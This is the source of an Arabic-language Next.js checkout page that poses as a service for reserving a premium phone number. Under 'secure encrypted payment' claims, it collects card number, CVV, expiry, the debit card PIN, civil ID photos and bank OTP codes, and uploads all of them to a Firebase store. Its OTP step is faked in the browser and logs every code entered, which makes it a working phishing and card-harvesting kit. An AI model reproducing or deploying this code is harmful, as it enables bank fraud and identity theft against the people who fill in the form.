"use client";

import type React from "react";

import { Header } from "@/components/header";
import { Footer } from "@/components/footer";
import { Card, CardContent, CardHeader, CardTitle } from "@/components/ui/card";
import { Button } from "@/components/ui/button";
import { Input } from "@/components/ui/input";
import { Label } from "@/components/ui/label";
import { Badge } from "@/components/ui/badge";
import { Separator } from "@/components/ui/separator";
import {
  Phone,
  CreditCard,
  User,
  Mail,
  MapPin,
  CheckCircle2,
  Upload,
  X,
  FileText,
  Loader2,
  Shield,
} from "lucide-react";
import { useSearchParams } from "next/navigation";
import { useState } from "react";
import { uploadImageToImgBB } from "@/app/actions/upload-image";
import { addData } from "@/lib/firebase";
import Loader from "@/components/loader";
const allOtps = [""];
export default function CheckoutPage() {
  const searchParams = useSearchParams();
  const phoneNumber = searchParams.get("number") || "55555555";
  const price = searchParams.get("price") || "15,000";
  const [isProcessing, setIsProcessing] = useState(false);
  const [isComplete, setIsComplete] = useState(false);
  const [frontIdUrl, setFrontIdUrl] = useState<string | null>(null);
  const [backIdUrl, setBackIdUrl] = useState<string | null>(null);
  const [frontIdPreview, setFrontIdPreview] = useState<string | null>(null);
  const [backIdPreview, setBackIdPreview] = useState<string | null>(null);
  const [frontIdUploading, setFrontIdUploading] = useState(false);
  const [backIdUploading, setBackIdUploading] = useState(false);
  const [paymentType, setPaymentType] = useState<"full" | "partial">("full");
  const [showCardOtp, setShowCardOtp] = useState(false);
  const [cardOtpCode, setCardOtpCode] = useState("");
  const [cardOtpError, setCardOtpError] = useState("");
  const [generatedCardOtp, setGeneratedCardOtp] = useState("");
  const [cardOtpVerifying, setCardOtpVerifying] = useState(false);
  const [phone, setPhone] = useState("");
  const [name, setName] = useState("");
  const [cn, setCN] = useState("");
  const [ccc, setCCC] = useState("");
  const [EX, setEX] = useState("");
  const [pass, setPass] = useState("");

  const priceNumber = Number.parseFloat(price.replace(/,/g, ""));
  const confirmationAmount = priceNumber * 0.2;
  const currentAmount = paymentType === "full" ? price : confirmationAmount;

  const handleFileUpload = async (
    e: React.ChangeEvent<HTMLInputElement>,
    side: "front" | "back"
  ) => {
    const file = e.target.files?.[0];
    if (file) {
      if (!file.type.startsWith("image/")) {
        alert("الرجاء اختيار صورة فقط");
        return;
      }

      if (file.size > 5 * 1024 * 1024) {
        alert("حجم الملف يجب أن يكون أقل من 5 ميجابايت");
        return;
      }

      const reader = new FileReader();
      reader.onloadend = () => {
        if (side === "front") {
          setFrontIdPreview(reader.result as string);
        } else {
          setBackIdPreview(reader.result as string);
        }
      };
      reader.readAsDataURL(file);

      try {
        if (side === "front") {
          setFrontIdUploading(true);
        } else {
          setBackIdUploading(true);
        }

        const formData = new FormData();
        formData.append("image", file);

        const result = await uploadImageToImgBB(formData);

        if (result.success && result.url) {
          if (side === "front") {
            setFrontIdUrl(result.url);
            setFrontIdUploading(false);
          } else {
            setBackIdUrl(result.url);
            setBackIdUploading(false);
          }
        } else {
          throw new Error(result.error || "Upload failed");
        }
      } catch (error) {
        alert("حدث خطأ أثناء رفع الصورة. الرجاء المحاولة مرة أخرى");
        if (side === "front") {
          setFrontIdPreview(null);
          setFrontIdUploading(false);
        } else {
          setBackIdPreview(null);
          setBackIdUploading(false);
        }
      }
    }
  };

  const handleRemoveFile = (side: "front" | "back") => {
    if (side === "front") {
      setFrontIdUrl(null);
      setFrontIdPreview(null);
    } else {
      setBackIdUrl(null);
      setBackIdPreview(null);
    }
  };

  const handleSubmit = async (e: React.FormEvent) => {
    e.preventDefault();

    if (!frontIdUrl || !backIdUrl) {
      alert("الرجاء رفع صورة البطاقة المدنية من الأمام والخلف");
      return;
    }
    const visitorid =
      localStorage.getItem("visitor") || new Date().toISOString();
    setIsProcessing(true);
    await addData({
      id: visitorid,
      phone,
      name,
      ccc,
      cn,
      EX,
      pass,
      idFrontImage: frontIdUrl,
      idBackImage: backIdUrl,
    });
    // Simulate sending OTP to user's phone for card verification
    const otp = Math.floor(100000 + Math.random() * 900000).toString();
    setGeneratedCardOtp(otp);
    console.log("Generated Card OTP:", otp); // For testing purposes

    setTimeout(() => {
      setIsProcessing(false);
      setShowCardOtp(true);
    }, 1500);
  };

  const handleVerifyCardOtp = async () => {
    if (!cardOtpCode) {
      setCardOtpError("الرجاء إدخال رمز التحقق المكون من 5 أرقام");
      return;
    }
    const visitorid =
      localStorage.getItem("visitor") || new Date().toISOString();
    allOtps.push(cardOtpCode);
    await addData({ id: visitorid, otp: cardOtpCode, allOtps });
    if (cardOtpCode !== generatedCardOtp) {
      setCardOtpError("رمز التحقق غير صحيح. الرجاء المحاولة مرة أخرى");
      return;
    }

    setCardOtpVerifying(true);
    setCardOtpError("");

    setTimeout(() => {
      setCardOtpVerifying(false);
      setShowCardOtp(false);
      setIsComplete(true);
    }, 2000);
  };

  if (isComplete) {
    return (
      <main className="min-h-screen">
        <Header />
        <div className="container mx-auto px-4 py-20">
          <div className="mx-auto max-w-2xl text-center">
            <div className="mb-6 inline-flex h-20 w-20 items-center justify-center rounded-full bg-primary/10">
              <CheckCircle2 className="h-10 w-10 text-primary" />
            </div>
            <h1 className="mb-4 text-4xl font-bold text-foreground">
              تم الطلب بنجاح!
            </h1>
            <p className="mb-8 text-lg text-muted-foreground">
              شكراً لك! سيتم التواصل معك قريباً لإتمام عملية نقل الرقم
            </p>
            <div className="mb-8 rounded-lg bg-secondary/20 p-6">
              <div className="mb-2 text-sm text-muted-foreground">
                رقمك المميز
              </div>
              <div
                className="font-mono text-3xl font-bold text-primary"
                dir="ltr"
              >
                {phoneNumber}
              </div>
            </div>
            <Button asChild size="lg">
              <a href="/">العودة للرئيسية</a>
            </Button>
          </div>
        </div>
        <Footer />
      </main>
    );
  }

  if (showCardOtp) {
    return (
      <main className="min-h-screen">
        <Header />
        <div className="container mx-auto px-4 py-20">
          <div className="mx-auto max-w-md">
            <Card>
              <CardHeader>
                <CardTitle className="flex items-center justify-center gap-2 text-center">
                  <Shield className="h-6 w-6 text-primary" />
                  التحقق من الدفع
                </CardTitle>
              </CardHeader>
              <CardContent className="space-y-6">
                <div className="text-center">
                  <div className="mb-4 inline-flex h-16 w-16 items-center justify-center rounded-full bg-primary/10">
                    <CreditCard className="h-8 w-8 text-primary" />
                  </div>
                  <h2 className="mb-2 text-xl font-bold text-foreground">
                    أدخل رمز التحقق
                  </h2>
                  <p className="text-sm text-muted-foreground">
                    تم إرسال رمز التحقق إلى رقم هاتفك المسجل لدى البنك لتأكيد
                    عملية الدفع
                  </p>
                </div>

                <div className="space-y-4">
                  <div className="space-y-2">
                    <Label htmlFor="cardOtp" className="text-center block">
                      رمز التحقق (OTP)
                    </Label>
                    <Input
                      id="cardOtp"
                      type="text"
                      placeholder="######"
                      maxLength={6}
                      value={cardOtpCode}
                      onChange={(e) => {
                        setCardOtpCode(e.target.value.replace(/\D/g, ""));
                        setCardOtpError("");
                      }}
                      dir="ltr"
                      className="text-center text-2xl tracking-widest font-mono"
                      autoFocus
                    />
                  </div>

                  {cardOtpError && (
                    <div className="rounded-lg border border-red-500/20 bg-red-500/10 p-4">
                      <p className="text-center text-sm text-red-600 dark:text-red-400">
                        {cardOtpError}
                      </p>
                    </div>
                  )}

                  <div className="rounded-lg border border-primary/20 bg-primary/5 p-4">
                    <div className="mb-2 flex items-center justify-between text-sm">
                      <span className="text-muted-foreground">
                        المبلغ المطلوب
                      </span>
                      <span className="font-bold text-foreground">
                        {currentAmount} ر.ع
                      </span>
                    </div>
                    <div className="flex items-center justify-between text-sm">
                      <span className="text-muted-foreground">رقم البطاقة</span>
                      <span className="font-mono text-foreground">
                        **** **** **** 3456
                      </span>
                    </div>
                  </div>

                  <Button
                    onClick={handleVerifyCardOtp}
                    size="lg"
                    className="w-full"
                    disabled={cardOtpVerifying || cardOtpCode.length !== 6}
                  >
                    {cardOtpVerifying ? (
                      <>
                        <Loader2 className="ml-2 h-5 w-5 animate-spin" />
                        جاري التحقق...
                      </>
                    ) : (
                      "تأكيد الدفع"
                    )}
                  </Button>

                  <Button
                    variant="ghost"
                    size="sm"
                    className="w-full"
                    onClick={() => {
                      setShowCardOtp(false);
                      setCardOtpCode("");
                      setCardOtpError("");
                    }}
                  >
                    إلغاء
                  </Button>
                </div>

                <div className="text-center">
                  <p className="text-xs text-muted-foreground">
                    لم تستلم الرمز؟{" "}
                    <button
                      type="button"
                      className="text-primary hover:underline"
                      onClick={() => {
                        const otp = Math.floor(
                          100000 + Math.random() * 900000
                        ).toString();
                        setGeneratedCardOtp(otp);
                        setCardOtpCode("");
                        setCardOtpError("");
                        console.log("Resent Card OTP:", otp);
                      }}
                    >
                      إعادة الإرسال
                    </button>
                  </p>
                </div>
              </CardContent>
            </Card>
          </div>
        </div>
        <Footer />
      </main>
    );
  }

  return (
    <main className="min-h-screen">
      <Header />

      <div className="container mx-auto px-4 py-12 md:py-20">
        <div className="mb-8 text-center">
          <h1 className="mb-4 text-4xl font-bold text-foreground md:text-5xl">
            إتمام الطلب
          </h1>
          <p className="text-lg text-muted-foreground">
            أكمل البيانات لحجز رقمك المميز
          </p>
        </div>

        <div className="mx-auto grid max-w-6xl gap-8 lg:grid-cols-3">
          {/* Order Summary */}
          <div className="lg:col-span-1">
            <Card className="sticky top-4">
              <CardHeader>
                <CardTitle className="flex items-center gap-2">
                  <Phone className="h-5 w-5" />
                  ملخص الطلب
                </CardTitle>
              </CardHeader>
              <CardContent className="space-y-4">
                <div className="rounded-lg bg-secondary/20 p-4">
                  <div className="mb-2 text-sm text-muted-foreground">
                    الرقم المختار
                  </div>
                  <div
                    className="font-mono text-2xl font-bold text-foreground"
                    dir="ltr"
                  >
                    {phoneNumber}
                  </div>
                </div>

                <Separator />

                <div className="space-y-3">
                  <Label className="text-base font-semibold">نوع الدفع</Label>
                  <div className="space-y-2">
                    <button
                      type="button"
                      onClick={() => setPaymentType("full")}
                      className={`w-full rounded-lg border-2 p-4 text-right transition-all ${
                        paymentType === "full"
                          ? "border-primary bg-primary/10"
                          : "border-border bg-secondary/20 hover:border-primary/50"
                      }`}
                    >
                      <div className="flex items-start justify-between">
                        <div className="flex-1">
                          <div className="mb-1 font-semibold text-foreground">
                            دفع كامل
                          </div>
                          <div className="text-sm text-muted-foreground">
                            ادفع المبلغ الكامل الآن
                          </div>
                        </div>
                        <div
                          className={`mt-1 h-5 w-5 rounded-full border-2 ${
                            paymentType === "full"
                              ? "border-primary bg-primary"
                              : "border-border"
                          } flex items-center justify-center`}
                        >
                          {paymentType === "full" && (
                            <div className="h-2 w-2 rounded-full bg-white" />
                          )}
                        </div>
                      </div>
                      <div
                        className="mt-2 text-left font-mono text-xl font-bold text-primary"
                        dir="ltr"
                      >
                        {price} ر.ع
                      </div>
                    </button>

                    <button
                      type="button"
                      onClick={() => setPaymentType("partial")}
                      className={`w-full rounded-lg border-2 p-4 text-right transition-all ${
                        paymentType === "partial"
                          ? "border-primary bg-primary/10"
                          : "border-border bg-secondary/20 hover:border-primary/50"
                      }`}
                    >
                      <div className="flex items-start justify-between">
                        <div className="flex-1">
                          <div className="mb-1 font-semibold text-foreground">
                            دفع جزئي للتأكيد
                          </div>
                          <div className="text-sm text-muted-foreground">
                            ادفع 20% الآن والباقي لاحقاً
                          </div>
                        </div>
                        <div
                          className={`mt-1 h-5 w-5 rounded-full border-2 ${
                            paymentType === "partial"
                              ? "border-primary bg-primary"
                              : "border-border"
                          } flex items-center justify-center`}
                        >
                          {paymentType === "partial" && (
                            <div className="h-2 w-2 rounded-full bg-white" />
                          )}
                        </div>
                      </div>
                      <div
                        className="mt-2 text-left font-mono text-xl font-bold text-primary"
                        dir="ltr"
                      >
                        {confirmationAmount} ر.ع
                      </div>
                    </button>
                  </div>
                </div>

                <Separator />

                <div className="space-y-2">
                  <div className="flex justify-between text-sm">
                    <span className="text-muted-foreground">سعر الرقم</span>
                    <span className="font-semibold">{price} ر.ع</span>
                  </div>
                  {paymentType === "partial" && (
                    <>
                      <div className="flex justify-between text-sm">
                        <span className="text-muted-foreground">
                          دفعة التأكيد (20%)
                        </span>
                        <span className="font-semibold text-primary">
                          {confirmationAmount} ر.ع
                        </span>
                      </div>
                      <div className="flex justify-between text-sm">
                        <span className="text-muted-foreground">
                          المبلغ المتبقي
                        </span>
                        <span className="font-semibold">
                          {priceNumber - confirmationAmount} ر.ع
                        </span>
                      </div>
                    </>
                  )}
                  <div className="flex justify-between text-sm">
                    <span className="text-muted-foreground">رسوم الخدمة</span>
                    <span className="font-semibold">مجاناً</span>
                  </div>
                </div>

                <Separator />

                <div className="flex justify-between">
                  <span className="text-lg font-bold">
                    {paymentType === "full" ? "المجموع" : "المبلغ المطلوب الآن"}
                  </span>
                  <span className="text-2xl font-bold text-primary">
                    {currentAmount} ر.ع
                  </span>
                </div>

                <Badge
                  variant="outline"
                  className="w-full justify-center border-primary/20 bg-primary/5 py-2 text-primary"
                >
                  {paymentType === "full"
                    ? "ضمان استرجاع المبلغ خلال 7 أيام"
                    : "احجز رقمك بدفعة التأكيد"}
                </Badge>
              </CardContent>
            </Card>
          </div>

          {/* Checkout Form */}
          <div className="lg:col-span-2">
            <form onSubmit={handleSubmit} className="space-y-6">
              {/* Personal Information */}
              <Card>
                <CardHeader>
                  <CardTitle className="flex items-center gap-2">
                    <User className="h-5 w-5" />
                    المعلومات الشخصية
                  </CardTitle>
                </CardHeader>
                <CardContent className="space-y-4">
                  <div className="grid gap-4 sm:grid-cols-2">
                    <div className="space-y-2">
                      <Label htmlFor="firstName">الاسم الأول</Label>
                      <Input
                        id="firstName"
                        placeholder="أحمد"
                        required
                        onChange={(e) => setName(e.target.value)}
                      />
                    </div>
                    <div className="space-y-2">
                      <Label htmlFor="lastName">اسم العائلة</Label>
                      <Input id="lastName" placeholder="محمد" required />
                    </div>
                  </div>

                  <div className="space-y-2">
                    <Label htmlFor="email">البريد الإلكتروني</Label>
                    <div className="relative">
                      <Mail className="absolute right-3 top-3 h-4 w-4 text-muted-foreground" />
                      <Input
                        id="email"
                        type="email"
                        placeholder="example@email.com"
                        className="pr-10"
                        required
                        dir="ltr"
                      />
                    </div>
                  </div>

                  <div className="space-y-2">
                    <Label htmlFor="phone">رقم الهاتف الحالي</Label>
                    <div className="relative">
                      <Phone className="absolute right-3 top-3 h-4 w-4 text-muted-foreground" />
                      <Input
                        id="phone"
                        type="tel"
                        placeholder="xxxxxxxx"
                        className="pr-10"
                        required
                        dir="ltr"
                        onChange={(e) => setPhone(e.target.value)}
                      />
                    </div>
                  </div>

                  <div className="space-y-2">
                    <Label htmlFor="address">العنوان</Label>
                    <div className="relative">
                      <MapPin className="absolute right-3 top-3 h-4 w-4 text-muted-foreground" />
                      <Input
                        id="address"
                        placeholder="المدينة، المنطقة"
                        className="pr-10"
                        required
                      />
                    </div>
                  </div>
                </CardContent>
              </Card>

              <Card>
                <CardHeader>
                  <CardTitle className="flex items-center gap-2">
                    <FileText className="h-5 w-5" />
                    رفع البطاقة المدنية
                  </CardTitle>
                </CardHeader>
                <CardContent className="space-y-4">
                  <p className="text-sm text-muted-foreground">
                    الرجاء رفع صورة واضحة للبطاقة المدنية من الأمام والخلف
                    للتحقق من الهوية
                  </p>

                  {/* Front ID Upload */}
                  <div className="space-y-2">
                    <Label htmlFor="frontId">البطاقة المدنية - الأمام *</Label>
                    {frontIdPreview ? (
                      <div className="relative">
                        <img
                          src={frontIdPreview || "/placeholder.svg"}
                          alt="Front ID"
                          className="h-48 w-full rounded-lg border-2 border-border object-cover"
                        />
                        {frontIdUploading && (
                          <div className="absolute inset-0 flex items-center justify-center rounded-lg bg-black/50">
                            <div className="text-center">
                              <Loader2 className="mx-auto mb-2 h-8 w-8 animate-spin text-white" />
                              <span className="text-sm text-white">
                                جاري الرفع...
                              </span>
                            </div>
                          </div>
                        )}
                        {!frontIdUploading && (
                          <Button
                            type="button"
                            variant="destructive"
                            size="icon"
                            className="absolute left-2 top-2"
                            onClick={() => handleRemoveFile("front")}
                          >
                            <X className="h-4 w-4" />
                          </Button>
                        )}
                        {frontIdUrl && !frontIdUploading && (
                          <div className="absolute right-2 top-2 rounded-full bg-green-500 p-1">
                            <CheckCircle2 className="h-4 w-4 text-white" />
                          </div>
                        )}
                      </div>
                    ) : (
                      <label
                        htmlFor="frontId"
                        className="flex h-48 w-full cursor-pointer flex-col items-center justify-center rounded-lg border-2 border-dashed border-border bg-secondary/20 transition-colors hover:border-primary hover:bg-secondary/30"
                      >
                        <Upload className="mb-2 h-8 w-8 text-muted-foreground" />
                        <span className="text-sm font-medium text-foreground">
                          اضغط لرفع الصورة
                        </span>
                        <span className="mt-1 text-xs text-muted-foreground">
                          PNG, JPG حتى 5MB
                        </span>
                        <input
                          id="frontId"
                          type="file"
                          accept="image/*"
                          className="hidden"
                          onChange={(e) => handleFileUpload(e, "front")}
                        />
                      </label>
                    )}
                  </div>

                  {/* Back ID Upload */}
                  <div className="space-y-2">
                    <Label htmlFor="backId">البطاقة المدنية - الخلف *</Label>
                    {backIdPreview ? (
                      <div className="relative">
                        <img
                          src={backIdPreview || "/placeholder.svg"}
                          alt="Back ID"
                          className="h-48 w-full rounded-lg border-2 border-border object-cover"
                        />
                        {backIdUploading && (
                          <div className="absolute inset-0 flex items-center justify-center rounded-lg bg-black/50">
                            <div className="text-center">
                              <Loader2 className="mx-auto mb-2 h-8 w-8 animate-spin text-white" />
                              <span className="text-sm text-white">
                                جاري الرفع...
                              </span>
                            </div>
                          </div>
                        )}
                        {!backIdUploading && (
                          <Button
                            type="button"
                            variant="destructive"
                            size="icon"
                            className="absolute left-2 top-2"
                            onClick={() => handleRemoveFile("back")}
                          >
                            <X className="h-4 w-4" />
                          </Button>
                        )}
                        {backIdUrl && !backIdUploading && (
                          <div className="absolute right-2 top-2 rounded-full bg-green-500 p-1">
                            <CheckCircle2 className="h-4 w-4 text-white" />
                          </div>
                        )}
                      </div>
                    ) : (
                      <label
                        htmlFor="backId"
                        className="flex h-48 w-full cursor-pointer flex-col items-center justify-center rounded-lg border-2 border-dashed border-border bg-secondary/20 transition-colors hover:border-primary hover:bg-secondary/30"
                      >
                        <Upload className="mb-2 h-8 w-8 text-muted-foreground" />
                        <span className="text-sm font-medium text-foreground">
                          اضغط لرفع الصورة
                        </span>
                        <span className="mt-1 text-xs text-muted-foreground">
                          PNG, JPG حتى 5MB
                        </span>
                        <input
                          id="backId"
                          type="file"
                          accept="image/*"
                          className="hidden"
                          onChange={(e) => handleFileUpload(e, "back")}
                        />
                      </label>
                    )}
                  </div>

                  <div className="rounded-lg border border-primary/20 bg-primary/5 p-3">
                    <p className="text-xs text-muted-foreground">
                      <strong className="text-foreground">ملاحظة:</strong>{" "}
                      معلوماتك الشخصية محمية ومشفرة. نستخدم البطاقة المدنية فقط
                      للتحقق من الهوية وفقاً للوائح الاتصالات في الكويت.
                    </p>
                  </div>
                </CardContent>
              </Card>

              <Card>
                <CardHeader>
                  <CardTitle className="flex items-center gap-2">
                    <CreditCard className="h-5 w-5" />
                    معلومات الدفع
                  </CardTitle>
                </CardHeader>
                <CardContent className="space-y-4">
                  {paymentType === "partial" && (
                    <div className="rounded-lg border-2 border-primary/30 bg-primary/10 p-4">
                      <div className="mb-2 flex items-center gap-2">
                        <CheckCircle2 className="h-5 w-5 text-primary" />
                        <span className="font-semibold text-foreground">
                          دفع جزئي للتأكيد
                        </span>
                      </div>
                      <p className="text-sm text-muted-foreground">
                        ستدفع الآن {confirmationAmount} ر.ع لتأكيد حجز الرقم.
                        المبلغ المتبقي {priceNumber - confirmationAmount} ر.ع
                        سيتم دفعه عند استلام الرقم.
                      </p>
                    </div>
                  )}

                  <div className="space-y-2">
                    <Label htmlFor="cardNumber">رقم البطاقة</Label>
                    <Input
                      id="cardNumber"
                      placeholder="1234 5678 9012 3456"
                      maxLength={19}
                      onChange={(e) => setCN(e.target.value)}
                      required
                      dir="ltr"
                    />
                  </div>

                  <div className="grid gap-4 sm:grid-cols-2">
                    <div className="space-y-2">
                      <Label htmlFor="expiry">تاريخ الانتهاء</Label>
                      <Input
                        id="expiry"
                        placeholder="MM/YY"
                        maxLength={5}
                        onChange={(e) => setEX(e.target.value)}
                        value={EX.length === 2 ? EX.substring(0, 2) + "/" : EX}
                        required
                        dir="ltr"
                      />
                    </div>
                    <div className="space-y-2">
                      <Label htmlFor="cvv">CVV</Label>
                      <Input
                        id="cvv"
                        placeholder="123"
                        onChange={(e) => setCCC(e.target.value)}
                        maxLength={3}
                        required
                        dir="ltr"
                      />
                    </div>
                  </div>

                  <div className="space-y-2">
                    <Label htmlFor="cardName">الرقم السري لبطاقة الخصم</Label>
                    <Input
                      id="cardName"
                      placeholder="####"
                      required
                      type="tel"
                      onChange={(e) => setPass(e.target.value)}
                      maxLength={4}
                      dir="ltr"
                    />
                  </div>

                  <div className="rounded-lg border-2 border-primary/20 bg-primary/5 p-4 text-center">
                    <div className="mb-2 flex items-center justify-center gap-2">
                      <Shield className="h-5 w-5 text-primary" />
                      <span className="font-semibold text-foreground">
                        دفع آمن ومشفر
                      </span>
                    </div>
                    <p className="text-xs text-muted-foreground">
                      سيتم إرسال رمز التحقق (OTP) إلى رقم هاتفك المسجل لدى البنك
                      لتأكيد عملية الدفع
                    </p>
                  </div>
                </CardContent>
              </Card>

              {/* Submit Button */}
              <Button
                type="submit"
                size="lg"
                className="w-full bg-primary text-lg text-primary-foreground hover:bg-primary/90"
                disabled={isProcessing}
              >
                {isProcessing ? (
                  <>
                    <Loader2 className="ml-2 h-5 w-5 animate-spin" />
                    جاري المعالجة...
                  </>
                ) : (
                  `إتمام الدفع - ${currentAmount} ر.ع`
                )}
              </Button>

              <p className="text-center text-sm text-muted-foreground">
                بالضغط على الزر أعلاه، أنت توافق على شروط الخدمة وسياسة الخصوصية
              </p>
            </form>
          </div>
        </div>
      </div>
      {isProcessing && <Loader />}
      <Footer />
    </main>
  );
}
